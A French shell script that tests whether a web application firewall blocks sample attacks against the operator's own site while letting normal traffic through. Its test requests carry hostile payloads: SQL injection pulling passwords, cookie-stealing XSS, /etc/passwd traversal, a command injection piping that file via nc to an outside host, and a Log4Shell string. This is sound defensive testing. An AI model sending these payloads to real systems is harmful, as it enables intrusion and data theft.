#!/bin/sh
# Envoie du trafic normal et des attaques d'essai à JOKKO, puis dit si le WAF laisse passer et bloque comme prévu.
#   ./outils/verifier-waf.sh https://ADRESSE [options curl]
# À lancer seulement sur son propre site, avec WAF_MODE=On. En DetectionOnly, les attaques ne sont pas bloquées.
set -u
SITE=${1:?"Usage : $0 https://ADRESSE [options curl]"}
shift
echecs=0

# verifier NOM bloque|passe [arguments de curl]. Le WAF répond 403 sans corps ; l'API, un 403 avec un corps JSON.
verifier() {
  nom=$1 attendu=$2
  shift 2
  reponse=$(curl -s -o /dev/null -m 15 -w '%{http_code} %{size_download}' "$@")
  case $reponse in
    "403 0" | "413 0") obtenu=bloque ;;
    000*) obtenu=injoignable ;;
    *) obtenu=passe ;;
  esac
  resultat=OK
  [ "$obtenu" = "$attendu" ] || { resultat=ECHEC; echecs=$((echecs + 1)); }
  printf '%-6s %-46s %s (%s)\n' "$resultat" "$nom" "$obtenu" "${reponse% *}"
}

JSON='Content-Type: application/json'
ENTREE="$SITE/api/v1/acces/visiteurs"
IMAGE="$SITE/api/v1/rencontres/0b0f7c1e-52a5-4c11-9a53-6f1f0f6f7a01/images"
TRAVAIL=$(mktemp -d)
trap 'rm -rf "$TRAVAIL"' EXIT
{ printf '\377\330\377\340'; head -c 40000 /dev/urandom; } > "$TRAVAIL/image.jpg"
{ printf '{"a":"'; head -c 2500000 /dev/zero | tr '\0' 'a'; printf '"}'; } > "$TRAVAIL/gros.json"

echo "Trafic normal"
verifier "Page d'accueil" passe "$@" "$SITE/"
verifier "Lecture de l'API" passe "$@" "$SITE/api/v1/acces"
verifier "Entrée d'un visiteur (JSON)" passe "$@" -H "$JSON" -d '{"reglesVersion":"2026-12-26","majeurDeclare":true}' "$ENTREE"
verifier "Texte avec apostrophes et accents" passe "$@" -H "$JSON" -d '{"texte":"J'"'"'ai été banni à tort, c'"'"'est une erreur !"}' "$ENTREE"
verifier "Image à analyser" passe "$@" -H 'Content-Type: image/jpeg' --data-binary "@$TRAVAIL/image.jpg" "$IMAGE"

echo "Attaques dans l'adresse"
verifier "Injection SQL" bloque "$@" "$SITE/api/v1/acces?id=1%27%20OR%20%271%27=%271%27%20UNION%20SELECT%20password%20FROM%20users--"
verifier "Script (XSS)" bloque "$@" "$SITE/?q=%3Cscript%3Ealert(1)%3C/script%3E"
verifier "Lecture de fichier" bloque "$@" "$SITE/?f=../../../../etc/passwd"

echo "Attaques dans le corps"
verifier "Injection SQL en JSON" bloque "$@" -H "$JSON" -d '{"codeInvitation":"1'"'"' OR '"'"'1'"'"'='"'"'1'"'"' UNION SELECT password FROM users--"}' "$ENTREE"
verifier "Script en JSON" bloque "$@" -H "$JSON" -d '{"codeInvitation":"<script>alert(document.cookie)</script>"}' "$ENTREE"
verifier "Commande système en JSON" bloque "$@" -H "$JSON" -d '{"codeInvitation":"; cat /etc/passwd | nc 192.0.2.9 4444"}' "$ENTREE"
verifier "Log4Shell en JSON" bloque "$@" -H "$JSON" -d '{"codeInvitation":"${jndi:ldap://exemple.invalid/a}"}' "$ENTREE"
verifier "Attaque cachée derrière un faux type" bloque "$@" -H 'Content-Type: application/octet-stream' -d '{"codeInvitation":"<script>alert(1)</script>"}' "$ENTREE"
verifier "Type image hors de l'envoi d'images" bloque "$@" -H 'Content-Type: image/jpeg' -d '<script>alert(1)</script>' "$ENTREE"
verifier "Fausse image" bloque "$@" -H 'Content-Type: image/jpeg' -d '<script>alert(1)</script>' "$IMAGE"
verifier "Corps de plus de 2 Mo" bloque "$@" -H "$JSON" --data-binary "@$TRAVAIL/gros.json" "$ENTREE"

echo
[ "$echecs" -eq 0 ] && echo "Tout est conforme." && exit 0
echo "$echecs contrôle(s) non conforme(s)." && exit 1
